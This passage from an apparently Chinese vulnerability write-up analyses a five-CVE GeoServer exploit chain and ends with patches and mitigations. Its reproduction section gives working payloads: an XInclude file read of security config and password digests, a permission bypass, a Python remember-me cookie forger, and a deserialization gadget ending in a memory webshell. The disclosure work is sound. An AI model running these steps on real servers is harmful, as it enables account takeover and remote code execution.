https://github.com/geoserver/geoserver/blob/3.0.0/data/release/security/services.properties[7]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZic3Hn6soaRGAicibFXmtHkKpicwH7SlLaWd5lLndLSLbcxTzWiaLq2MG2KiaB3n98ibIibvetnLNDa76p44emPmvTV8HgKuIDV2oegMc/640?wx_fmt=png&from=appmsg "null")  
  
出厂的 services.properties  
 只把存储查询的写操作给了管理员：  
```
wfs.DropStoredQuery=ADMIN,GROUP_ADMIN
wfs.CreateStoredQuery=ADMIN,GROUP_ADMIN
```  
### 3、漏洞三：转义文本落盘时变成活的 XInclude（CVE-2026-120705）  
  
**代码位置**  
（GeoTools 部分取 tag 35.0  
，其余 tag 3.0.0  
）：  
  
•  
把 value 当新 XML 重解析的 QueryExpressionTextTypeBinding.encode()  
：GeoTools  
https://github.com/geotools/geotools/blob/35.0/modules/extension/xsd/xsd-wfs/src/main/java/org/geotools/wfs/v2_0/bindings/QueryExpressionTextTypeBinding.java[#L87]()  
-L104[8]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaYicA9s7xVBH2yX55J5yQCOG8AJ2xuia57rdbqstRetcv5nxlq2elKaWRPkecEq4hn2YpRhTS5Nibwj3vXOCjjpvO4C1picLL0M9cE/640?wx_fmt=png&from=appmsg "null")  
  
有了匿名写存储查询的能力，下一个漏洞利用"查询文本"字段做文章。  
```
<wfs:Query typeNames="">
  <xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns=""
    href="file:///opt/geoserver_data/security/config.xml" parse="text"/>
  <xi:include ... href="file:///.../users.xml" parse="xml"/>
</wfs:Query>
```  
  
请求解析器把 <  
 解码成字符 <  
，GeoTools 解析 WFS 时把字符数据追加进 QueryExpressionTextType.value  
——此时它是纯文本。落盘走 putStoredQuery()  
 的 Encoder，对 QueryExpressionTextType  
 的编码绑定是 GeoTools 35.0 的 QueryExpressionTextTypeBinding.encode()  
。104 行把 value  
 当**新的 XML 文档**  
重新 SAX 解析——字面 <  
 从这一刻起成了标记（91 行的 !isIsPrivate()  
 也是 PoC 里 isPrivate="false"  
 必须显式写的原因）。断点现场显示解码后的文本已经躺在 EMF 对象的 value  
 字段里，重解析后落盘的文件里 include 已是**活的元素**  
（Encoder 序列化时把前缀改成了 null:  
，但命名空间 URI 仍是标准 XInclude，按 URI 识别不影响后续展开）。公开的 DescribeStoredQueries  
 操作会用**新建的解析器**  
重读这个文件（StoredQueryProvider.java:245  
），而 GeoTools 构建 SAX 工厂时 XMLUtils  
 里有一行 factory.setXIncludeAware(!supportDTD)  
——DTD 支持关着（防 XXE），**XInclude 因此开着**  
。启动早期 GeoserverInitStartupListener  
 又往 GeoTools 的进程级 hints 里装了 NullEntityResolver  
：宣称所有协议都能解析、实际返回 null，等于让解析器自己去打开 file:  
 引用。两个安全开关在这里正好错位：XXE 被防住了，XInclude 没防。  
  
•  
落盘与重读的 putStoredQuery()  
 / parseStoredQuery()  
：  
https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java[#L216]()  
-L248[9]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZCd4TlwxmZ6GPRTLr8Fksa09pvOQbouvnPUNBbVIaPUXZ7BGIlQVDA3tz5jZ4ySR3rY3w9uUFCqJCoy13iajOyV4DRH4TnTI28/640?wx_fmt=png&from=appmsg "null")  
  
•setXIncludeAware(!supportDTD)  
 所在的 XMLUtils  
：GeoTools  
  
https://github.com/geotools/geotools/blob/35.0/modules/library/xml/src/main/java/org/geotools/xml/XMLUtils.java[#L283]()  
-L300[10]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaY78Bxia9xVJqTb1D1QhEd2wNQZENNtKU1jSicYg5xaicqHOI3R2SvysiaicElpOtMl63b38Fve4OoJxgw1a36gjSPVr7r0dVHM1ctw/640?wx_fmt=png&from=appmsg "null")  
  
•NullEntityResolver  
（是 GeoTools 的类，不是 GeoServer 的）  
  
https://github.com/geotools/geotools/blob/35.0/modules/library/metadata/src/main/java/org/geotools/util/NullEntityResolver.java[#L34]()  
-L61[11]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09Pvabm2tlaDvThZae5UNdyic4eLtOg1cauOYQ9ibWPsp4HIsVpUPibf8gnRfKh4DorxGP1woyUYyNEa6fR15Rr24abBRIiagqxqoNcicmU/640?wx_fmt=png&from=appmsg "null")  
  
•  
安装 resolver 的 GeoserverInitStartupListener  
  
https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/GeoserverInitStartupListener.java[#L94]()  
-L100[12]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaYBpcJKfGialuzBbiaQ28KGV9vYbvAzL2In6MG1h3a2pSgMsgbic9oXTMNVKm0gDk6DVomjKc44ib5CoBBQericGVk0P7tSgSR54LwY/640?wx_fmt=png&from=appmsg "null")  
### 4、漏洞四：不用破密码，直接签 Cookie（CVE-2026-129245）  
  
**代码位置**  
：  
  
•用户名@用户组服务名  
 的解析 RememberMeUserDetailsService  
：  
https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/rememberme/RememberMeUserDetailsService.java[#L47]()  
[13]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaaWqZ2lHaXj71C3VZSicfk3UVd4dAfqXUDzrI9sYQhMPXjoLM0uzPywEiar69x4XUtlyqf2OEmLaQ6KT7qKtia9iame7aCfsfRJXVk/640?wx_fmt=png&from=appmsg "null")  
  
•  
验证签名的 processAutoLoginCookie()  
：Spring Security  
https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/TokenBasedRememberMeServices.java[#L139]()  
[14]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZv0akGzibtTSGqvL2SsYFgIHIXXu4RbIKsul0fgptMxqVJdMFkLBmptd4ia4m7JnFnSeA7iboO32WzaF1QaAbRBqxom1rDnds5AA/640?wx_fmt=png&from=appmsg "null")  
  
•  
自动登录入口 RememberMeAuthenticationFilter.doFilter()  
：同目录  
https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/RememberMeAuthenticationFilter.java[#L118]()  
[15]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvabuNEbGXIkaN8Sxqq8TlrNBO5ERl7TPuPCErRcIVMAG9OESFT6hrEnj2tqOWjicRQxRICLJ4T3aCx3FvibRZQmtSS3YKEPnMSrTY/640?wx_fmt=png&from=appmsg "null")  
  
GeoServer 的 remember-me 用户名格式是 用户名@用户组服务名  
，默认管理员就是 admin@default  
。Spring Security 7.0.5 的 TokenBasedRememberMeServices  
 校验签名的方式是对 username:tokenExpiryTime:password:getKey()  
 做 SHA-256——password  
（摘要）和 key  
 都已经从漏洞三拿到，攻击者在本地就能算出合法签名，拼出 Cookie。  
  
不带任何凭据访问管理员页面，本来会被 302 到登录表单。  
  
给浏览器只塞这一枚伪造的 remember-me Cookie（无 JSESSIONID、无账密）再访问同一页面，RememberMeAuthenticationFilter  
 直接完成自动登录——断点栈是 TokenBasedRememberMeServices.processAutoLoginCookie:139 ← RememberMeAuthenticationFilter.doFilter:118  
，username = "admin@default"  
：  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaZ8tdkqHZyBQzYYrBYjOKXIBcaibJaGsia2p21QHqicV3RbK7F1nJd6B1DqHQhYjx1XUsZjFd199yicCq0KZXjRLg2SswSFWGfb2JE/640?wx_fmt=png&from=appmsg "null")  
### 5、漏洞五：JDBC 用户服务的 OTHER 列反序列化（CVE-2026-129242）  
  
管理员之后路就宽了：REST 的 PUT /rest/resource/...  
 能往数据目录写文件，POST /rest/security/usergroupservices  
 能注册新的用户组服务。GeoServer 自带 HSQLDB 驱动，JdbcSecurityConfigValidator  
 又允许本地 jdbc:hsqldb:file:  
 URL，所以可以把一个构造好的 HSQLDB 文件数据库传上去再注册成 JDBC 用户组服务。库里 user_props  
 表的关键在第三列类型是 OTHER  
（HSQLDB 对 Java 对象的列类型），用 setObject()  
 存进一个序列化对象图——经典的 PriorityQueue + BeanComparator(outputProperties) + Spring AOP 代理的 TemplatesImpl  
 gadget。  
  
反序列化的触发点在 gs-sec-jdbc  
 的 JDBCUserGroupService.getUserByUsername()  
：  
```
171:                ps2 = getDMLStatement("userprops.selectForUser", con);
174:                while (rs2.next()) {
175:                    String propName = rs2.getString(1);
176:                    Object propValue = rs2.getObject(2);      // ← 这里
```  
  
getObject()  
 对 HSQLDB 意味着 JDBCResultSet.getObject()  
 里 Types.OTHER  
 分支把列字节交给 JavaObjectData.getObject()  
，后者一行 InOutUtil.deserialize(data)  
 ——裸 new ObjectInputStream(...).readObject()  
，**没有任何 filter**  
。  
  
触发点 rs2.getObject(2)  
 所在的 getUserByUsername()  
：  
  
https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JDBCUserGroupService.java[#L155]()  
-L176[16]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaZ6JibNPCU9lsOqiaQ8wdE0mlpSL7Ltxl4ibZNWyd5NhFr7UUdv1zNyicC2xT9kibeWjx9Mf5kBhStma9Xmx09icYFMXjcuTOov4C7r0/640?wx_fmt=png&from=appmsg "null")  
  
查任意库内用户的分组就会先走 getUserByUsername  
 加载属性，gadget 起爆，defineClass  
 加载攻击者 translet 并实例化，构造器里的代码随之执行。到这一步，**一次性的命令执行已经打通**  
——但这正是本文后半程的起点：执行完就结束，没有会话、没有驻留，gadget 抛出的序列化异常还让触发请求 500。  
  
•  
放行 jdbc:hsqldb:file:  
 的 JdbcSecurityConfigValidator  
：  
https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JdbcSecurityConfigValidator.java[#L96]()  
-L111[17]  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvabDInic1JfAlyRe9mo1xP8XMVibliaicgh98OSj0j1x8s88JkjzZ118MAJzeiboeCyowia9xSql3Vzwd5dYLRJFqiaorDr9vlxZ2fX9oM/640?wx_fmt=png&from=appmsg "null")  
  
•  
触发入口 UsersRestController  
（restconfig 模块）：  
https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/security/UsersRestController.java[#L162]()  
[18]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaYG7NUPicQPyOHzuNKwBl9yph2ibrzFjnOA1pZ9mYRkeiazt2ywXpKnzvVIIziaZVgaiat8XC7ZLicWcUU7zRxWLtaAIibw1DnRibpGrOM/640?wx_fmt=png&from=appmsg "null")  
  
•  
上传入口 ResourceController  
：  
https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/resources/ResourceController.java[#L328]()  
-L350[19]  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaaJ3ibmQEGEEVzAE4fkyibDHVq94chG7tNWCA2LG3mlDm9cj2Nm9Pr5POsIYtQ70ZTicuZXQiczY9LtRwJ4vWbHLY4L4DEg33KnibEE/640?wx_fmt=png&from=appmsg "null")  
  
•  
HSQLDB 反序列化链（2.7.2）：hsqldb/src/org/hsqldb/jdbc/JDBCResultSet.java  
 → hsqldb/src/org/hsqldb/types/JavaObjectData.java  
 → hsqldb/src/org/hsqldb/lib/InOutUtil.java  
（hsqldb-2.7.2.jar  
）  
### 6、完整调用链  
```
漏洞二（权限绕过，CVE-2026-129243）
  POST /geoserver/wfs  service="x/WFS"
    -> Dispatcher.findService(            Dispatcher.java:1265   剥掉 "x/"，按 "WFS" 找到服务（只改局部变量）
    -> Dispatcher.service(                Dispatcher.java:674    只挂 serviceDescriptor，Request.service 仍是 "x/WFS"
    -> OperationSecurityCallback.operationDispatched(   OperationSecurityCallback.java:48
    -> 规则循环 :57-:64                    "wfs" != "x/WFS" → bestMatch=null → 角色检查跳过

漏洞三（XInclude 文件读，CVE-2026-120705）
  POST /geoserver/wfs  CreateStoredQuery（经漏洞二匿名通过）
    -> Dispatcher.execute(                Dispatcher.java:1008
    -> CreateStoredQuery.run(             CreateStoredQuery.java:52
    -> StoredQueryProvider.putStoredQuery(   StoredQueryProvider.java:227
    -> QueryExpressionTextTypeBinding.encode(  QueryExpressionTextTypeBinding.java:104
                                           重解析 value 文本 → 活的 xi:include 落盘
  GET /geoserver/wfs  DescribeStoredQueries
    -> DescribeStoredQueries.run(         DescribeStoredQueries.java:43
    -> StoredQueryProvider.getStoredQuery(   StoredQueryProvider.java:190
    -> StoredQueryProvider.parseStoredQuery(  StoredQueryProvider.java:245   新 Parser，XInclude 开、resolver 为 null

漏洞四（伪造 Cookie，CVE-2026-129245）
  GET /web/.../StatusPage  Cookie: remember-me=<伪造>
    -> RememberMeAuthenticationFilter.doFilter(   RememberMeAuthenticationFilter.java:118
    -> TokenBasedRememberMeServices.processAutoLoginCookie(  TokenBasedRememberMeServices.java:139

漏洞五（反序列化，CVE-2026-129242）
  GET /rest/security/usergroup/service/{svc}/user/PWN/groups （漏洞四的 admin 会话）
    -> UsersRestController.getGroupsFromUser(    UsersRestController.java:162
    -> JDBCUserGroupService.getUserByUsername(   JDBCUserGroupService.java:176   rs2.getObject(2)
    -> DelegatingResultSet.getObject(           DelegatingResultSet.java:325   DBCP 两层
    -> JDBCResultSet.getObject( → JavaObjectData.getObject( → InOutUtil.deserialize(
                                             裸 ObjectInputStream.readObject()，无 filter
```  
## 八、漏洞复现与利用验证  
### 1、五个漏洞分步复现  
  
**漏洞一：超长 ID 泄露数据目录路径。**  
 匿名 POST 一个 4092 字符 storedQuery_id  
 的 GetFeature：  
```
python -c "print('A'*4092, end='')" > longid.txt
set /p LONGID=<longid.txt
curl -s -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data "<?xml version=\"1.0\"?><wfs:GetFeature service=\"WFS\" version=\"2.0.0\" xmlns:wfs=\"http://www.opengis.net/wfs/2.0\"><wfs:StoredQuery id=\"%LONGID%\"/></wfs:GetFeature>" > stage1-out.xml
python -c "import re; t=open('stage1-out.xml',encoding='utf-8').read(); m=re.search(r'/[^ ]*/wfs/query/A+\.xml', t); print(m.group(0) if m else 'MISS')"
```  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaY4GLPtDzJQzeogy83quNvZkrXALSSLBDdUzUndWxEEE7KAicSTPgy5AurlTxmLiatauIu3R4tLJjvqUl0bIL0LU66T9sOzdQiaf0/640?wx_fmt=png&from=appmsg "null")  
  
异常文本完整回显 /opt/geoserver_data/wfs/query/AAA….xml  
，掐掉 /wfs/query/  
 后面的部分就是数据目录 /opt/geoserver_data  
，漏洞三要用。  
  
**漏洞二：**x/WFS**绕过检查。**  
 把基线二的请求体里 service="WFS"  
 改成 service="x/WFS"  
 重发：  
```
curl -s -o NUL -w "%{http_code}\n" -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data "<?xml version=\"1.0\"?><wfs:CreateStoredQuery service=\"x/WFS\" version=\"2.0.0\" xmlns:wfs=\"http://www.opengis.net/wfs/2.0\"><wfs:StoredQueryDefinition id=\"probe2\"><wfs:QueryExpressionText returnFeatureTypes=\"\" language=\"urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression\" isPrivate=\"false\"><wfs:Query typeNames=\"\">test</wfs:Query></wfs:QueryExpressionText></wfs:StoredQueryDefinition></wfs:CreateStoredQuery>"
```  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvabvSkLcYA93AbmvrG1WfOxcbpvnryiapDvoAq9bhCCWtcVaeiaWcLXul1nU9kXzVKt5POgn8tkbZZsgSibNjqP7tjg6mdI03NZtes/640?wx_fmt=png&from=appmsg "null")  
  
service=WFS  
 401，service=x/WFS  
 200 存储成功。用完删掉：  
```
curl -s "http://localhost:18080/geoserver/wfs?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id=probe2" -o NUL
```  
  
**漏洞三：XInclude 读密钥与摘要。**  
 把下面的 XML 存成 chain3.xml  
：  
```
<?xml version="1.0" encoding="UTF-8"?>
<wfs:CreateStoredQuery service="x/WFS" version="2.0.0" xmlns:wfs="http://www.opengis.net/wfs/2.0">
 <wfs:StoredQueryDefinition id="mem-step3">
  <wfs:QueryExpressionText returnFeatureTypes="" language="urn:ogc:def:queryLanguage:OGC-WFS::WFSQueryExpression" isPrivate="false">
   <wfs:Query typeNames=""><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns="" href="file:///opt/geoserver_data/security/config.xml" parse="text"/><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" xmlns="" href="file:///opt/geoserver_data/security/usergroup/default/users.xml" parse="xml"/></wfs:Query>
  </wfs:QueryExpressionText>
</wfs:StoredQueryDefinition>
</wfs:CreateStoredQuery>
curl -s -X POST http://localhost:18080/geoserver/wfs -H "Content-Type: application/xml" --data @chain3.xml -o NUL -w "%{http_code}\n"
curl -s "http://localhost:18080/geoserver/wfs?service=WFS&version=2.0.0&request=DescribeStoredQueries&storedQuery_id=mem-step3" -o chain3-out.xml
python -c "import re; t=open('chain3-out.xml',encoding='utf-8').read(); m=re.search(r'<wfs:key>([^<]*)</wfs:key>', t); print(m.group(0) if m else 'MISS'); m=re.search(r'digest1:[0-9a-zA-Z+/=]+', t); print(m.group(0) if m else 'MISS')"
curl -s "http://localhost:18080/geoserver/wfs?service=x/WFS&version=2.0.0&request=DropStoredQuery&storedQuery_id=mem-step3" -o NUL
```  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvaaB77pzibfHNiatXH5T0HsiayvAdsxwsVeevicapicOEs2vmHXJgpp13xrK1j7tzSDI55qRAIqFkTDNugwfFk5cC3yjxD34ddcmuxiaY/640?wx_fmt=png&from=appmsg "null")  
  
digest 必须完整复制，只粘前半截会导致漏洞四签名对不上。  
  
**漏洞四：伪造 remember-me Cookie。**  
 存成 forge.py  
，把漏洞三拿到的 key 和完整 digest 填进去：  
```
import base64, hashlib, time, urllib.parse
KEY = "geoserver"                  
VERIFIER = "digest1:D9miJH/hVgfxZJscMafEtbtliG0ROxhLfsznyWfG38X2pda2JOSV4POi55PQI4tw"
username, expiry = "admin@default", int(time.time()*1000) + 3_600_000
sig = hashlib.sha256(f"{username}:{expiry}:{VERIFIER}:{KEY}".encode()).hexdigest()
fields = (username, str(expiry), "SHA256", sig)
token = base64.b64encode(":".join(urllib.parse.quote_plus(v, safe="*.-_") for v in fields).encode()).decode().rstrip("=")
print(f"remember-me={token}")
python forge.py > token.txt
set /p TOKEN=<token.txt
curl -s -D - -o NUL "http://localhost:18080/geoserver/web/wicket/bookmarkable/org.geoserver.web.admin.StatusPage" -H "Cookie: %TOKEN%" | findstr /i "HTTP/ Location Set-Cookie"
```  
  
<token>  
 是 forge.py 打印的值。不带 Cookie 时同一地址是 302 到登录页；带伪造 Cookie 后应看到 200，Set-Cookie  
 下发 admin 的 JSESSIONID，/rest/security/usergroupservices  
 返回 200。  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvabPoYrd0053ksBPre7hiaYTGpFOWzNTibSIAibxPn5pn9IxfENA0BukeuCKQze1FpfLw4mIP5afxTbT6LGv6ndCuT8NxXbW9En0BM/640?wx_fmt=png&from=appmsg "null")  
  
**漏洞五：反序列化命令执行。**  
  
REST 上传 payload.properties  
 / payload.script  
（内嵌命令执行 translet 的 HSQLDB 库）→ 注册 JDBC 用户组服务 → 请求 /rest/security/usergroup/service/jdbc_geoserver_poc/user/PWN/groups  
 触发：  
  
HTTP 500 正是 gadget 执行后的序列化异常，命令输出由 translet 写进 result.txt  
 再经 REST 读回。  
  
![img](https://mmbiz.qpic.cn/mmbiz_png/eMTyD09PvaauNmvkAlxe2ONXu0tLvavp5z5CYCJMGUIPyoJLg4KAh52zDBJibHfbpL5BF2ERRLkdiabFGN6Mia0O8x0NyV0cXBaJbAL0CjdCWM/640?wx_fmt=png&from=appmsg "null")  
  
**连接内存马**  
  
![img](https://mmbiz.qpic.cn/sz_mmbiz_png/eMTyD09PvabFvatKU4VD1oEvicRqTd2Q59bFzibNUupQ0qEwquXWbQVKhZnSxX9e70sotX7ia0DFkHicOiaE05TQBI1fRWk0MbGibqFon5K6W7wLE/640?wx_fmt=png&from=appmsg "null")  
## 九、修复措施  
### 1、安全更新  
  
升级到 **2.27.7 / 2.28.6 / 3.0.2**  
（镜像 docker.osgeo.org/geoserver:<tag>  
）。五个修复分别是：  
  
**GEOS-12240（漏洞一）**  
：超长 ID 提前返回，且异常不再挂 cause——commit：  
b4a4f6932e66313bec2b38b84f660e0de2cf32b9[20]  
  
**GEOS-12195（漏洞二）**  
：解析出服务后把规范名回写进 Request，安检与执行用同一个名字——commit（PR [#9922]()  
）：  
e5a79f69fc6d3375fc562ca89799a01796b58e9c[21]  
  
**GEOS-12199（漏洞三）**  
：reload 解析器改用 catalog 配置的 entity resolver，file:  
 引用不再放行——commit（PR [#9928]()  
，main）：  
be516f34d0934caa001fae5aaae57efd170a8899[22]  
；3.0.x backport（PR [#10080]()  
）：  
d258612eb5dd59a8eca0c141e9832f5753be7cdb[23]  
。配套 GeoTools GEOT-7938（35.2）。  
  
**remember-me 密钥（漏洞四，PR #10008）**  
：密钥不再读数据目录，改从 GEOSERVER_REMEMBERME_KEY  
 取，未配置则每次启动随机生成——commit：  
2b513c6ab7ee36ff82a3767d76c8f957740191d6[24]  
。注意副作用：随机密钥意味着重启后已发的 remember-me Cookie 全部失效；集群需显式设置同一 GEOSERVER_REMEMBERME_KEY  
。  
  
**GEOS-12239（漏洞五）**  
：属性值改按字符串读，OTHER  
 列不再进 ObjectInputStream  
——commit：  
64d16ce80cfb9d0170301dc9ec6b5471c1564d07[25]  
### 2、临时缓解措施  
  
1.  
反代层拒绝 service  
 参数值含 /  
 的 OGC 请求（掐断漏洞二的绕过）；  
2.  
从 web  
 过滤链中移除 rememberme  
（掐断漏洞四的会话铸造）；  
3.  
排查数据目录 wfs/query/  
 与 workspaces/*/wfs/query/  
 下不是自己创建的存储查询文件、/rest/security/usergroupservices  
 里陌生的 JDBC 服务；日志里超长 storedQuery_id  
 的 400 应告警。  
## 十、参考  
  
•  
GHSA-4v26-c537-jvxc：  
https://github.com/geoserver/geoserver/security/advisories/GHSA-4v26-c537-jvxc（CVE-2026-129244）[26]  
•  
GHSA-rv5g-g2r9-58rj：  
https://github.com/geoserver/geoserver/security/advisories/GHSA-rv5g-g2r9-58rj（CVE-2026-129243）[27]  
•  
GHSA-39mw-5chv-jh47：  
https://github.com/geoserver/geoserver/security/advisories/GHSA-39mw-5chv-jh47（CVE-2026-120705）[28]  
•  
GHSA-hgm3-wq4h-8vvq：  
https://github.com/geoserver/geoserver/security/advisories/GHSA-hgm3-wq4h-8vvq（CVE-2026-129245）[29]  
•  
GHSA-9wf2-fcgq-vxhq：  
https://github.com/geoserver/geoserver/security/advisories/GHSA-9wf2-fcgq-vxhq（CVE-2026-129242）[30]  
•  
修复 commits：  
b4a4f69[31]  
 /   
e5a79f6[32]  
 /   
be516f3[33]  
（  
3.0.x: d258612[34]  
）/   
2b513c6[35]  
 /   
64d16ce[36]  
•  
版本发布：  
GeoServer 3.0.2[37]  
（2026-10-17）、  
2.27.7[38]  
（2026-10-18）、  
2.28.6[39]  
（2026-11-02）  
### References  
  
[1]  
: https://github.com/geoserver/geoserver/tree/3.0.0，GeoTools  
[2]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/platform/src/main/java/org/geoserver/platform/resource/FileSystemResourceStore.java#L416-L432  
[3]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java#L177-L193  
[4]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/util/OwsUtils.java  
[5]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/ows/src/main/java/org/geoserver/ows/Dispatcher.java#L1258-L1267  
[6]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/OperationSecurityCallback.java#L47-L64  
[7]  
: https://github.com/geoserver/geoserver/blob/3.0.0/data/release/security/services.properties  
[8]  
: https://github.com/geotools/geotools/blob/35.0/modules/extension/xsd/xsd-wfs/src/main/java/org/geotools/wfs/v2_0/bindings/QueryExpressionTextTypeBinding.java#L87-L104  
[9]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/wfs-core/src/main/java/org/geoserver/wfs/StoredQueryProvider.java#L216-L248  
[10]  
: https://github.com/geotools/geotools/blob/35.0/modules/library/xml/src/main/java/org/geotools/xml/XMLUtils.java#L283-L300  
[11]  
: https://github.com/geotools/geotools/blob/35.0/modules/library/metadata/src/main/java/org/geotools/util/NullEntityResolver.java#L34-L61  
[12]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/GeoserverInitStartupListener.java#L94-L100  
[13]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/main/src/main/java/org/geoserver/security/rememberme/RememberMeUserDetailsService.java#L47  
[14]  
: https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/TokenBasedRememberMeServices.java#L139  
[15]  
: https://github.com/spring-projects/spring-security/blob/7.0.5/web/src/main/java/org/springframework/security/web/authentication/rememberme/RememberMeAuthenticationFilter.java#L118  
[16]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JDBCUserGroupService.java#L155-L176  
[17]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/security/jdbc/src/main/java/org/geoserver/security/jdbc/JdbcSecurityConfigValidator.java#L96-L111  
[18]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/security/UsersRestController.java#L162  
[19]  
: https://github.com/geoserver/geoserver/blob/3.0.0/src/restconfig/src/main/java/org/geoserver/rest/resources/ResourceController.java#L328-L350  
[20]  
 b4a4f6932e66313bec2b38b84f660e0de2cf32b9: https://github.com/geoserver/geoserver/commit/b4a4f6932e66313bec2b38b84f660e0de2cf32b9  
[21]  
 e5a79f69fc6d3375fc562ca89799a01796b58e9c: https://github.com/geoserver/geoserver/commit/e5a79f69fc6d3375fc562ca89799a01796b58e9c  
[22]  
 be516f34d0934caa001fae5aaae57efd170a8899: https://github.com/geoserver/geoserver/commit/be516f34d0934caa001fae5aaae57efd170a8899  
[23]  
 d258612eb5dd59a8eca0c141e9832f5753be7cdb: https://github.com/geoserver/geoserver/commit/d258612eb5dd59a8eca0c141e9832f5753be7cdb  
[24]  
 2b513c6ab7ee36ff82a3767d76c8f957740191d6: https://github.com/geoserver/geoserver/commit/2b513c6ab7ee36ff82a3767d76c8f957740191d6  
[25]  
 64d16ce80cfb9d0170301dc9ec6b5471c1564d07: https://github.com/geoserver/geoserver/commit/64d16ce80cfb9d0170301dc9ec6b5471c1564d07  
[26]  
: https://github.com/geoserver/geoserver/security/advisories/GHSA-4v26-c537-jvxc（CVE-2026-129244）  
[27]  
: https://github.com/geoserver/geoserver/security/advisories/GHSA-rv5g-g2r9-58rj（CVE-2026-129243）  
[28]  
: https://github.com/geoserver/geoserver/security/advisories/GHSA-39mw-5chv-jh47（CVE-2026-120705）  
[29]  
: https://github.com/geoserver/geoserver/security/advisories/GHSA-hgm3-wq4h-8vvq（CVE-2026-129245）  
[30]  
: https://github.com/geoserver/geoserver/security/advisories/GHSA-9wf2-fcgq-vxhq（CVE-2026-129242）  
[31]  
 b4a4f69: https://github.com/geoserver/geoserver/commit/b4a4f6932e66313bec2b38b84f660e0de2cf32b9  
[32]  
 e5a79f6: https://github.com/geoserver/geoserver/commit/e5a79f69fc6d3375fc562ca89799a01796b58e9c  
[33]  
 be516f3: https://github.com/geoserver/geoserver/commit/be516f34d0934caa001fae5aaae57efd170a8899  
[34]  
 3.0.x: d258612: https://github.com/geoserver/geoserver/commit/d258612eb5dd59a8eca0c141e9832f5753be7cdb  
[35]  
 2b513c6: https://github.com/geoserver/geoserver/commit/2b513c6ab7ee36ff82a3767d76c8f957740191d6  
[36]  
 64d16ce: https://github.com/geoserver/geoserver/commit/64d16ce80cfb9d0170301dc9ec6b5471c1564d07  
[37]  
 GeoServer 3.0.2: https://github.com/geoserver/geoserver/releases/tag/3.0.2  
[38]  
 2.27.7: https://github.com/geoserver/geoserver/releases/tag/2.27.7  
[39]  
 2.28.6: https://github.com/geoserver/geoserver/releases/tag/2.28.6  
  
[40]  
   
: https://xz.aliyun.com/news/93520  
  
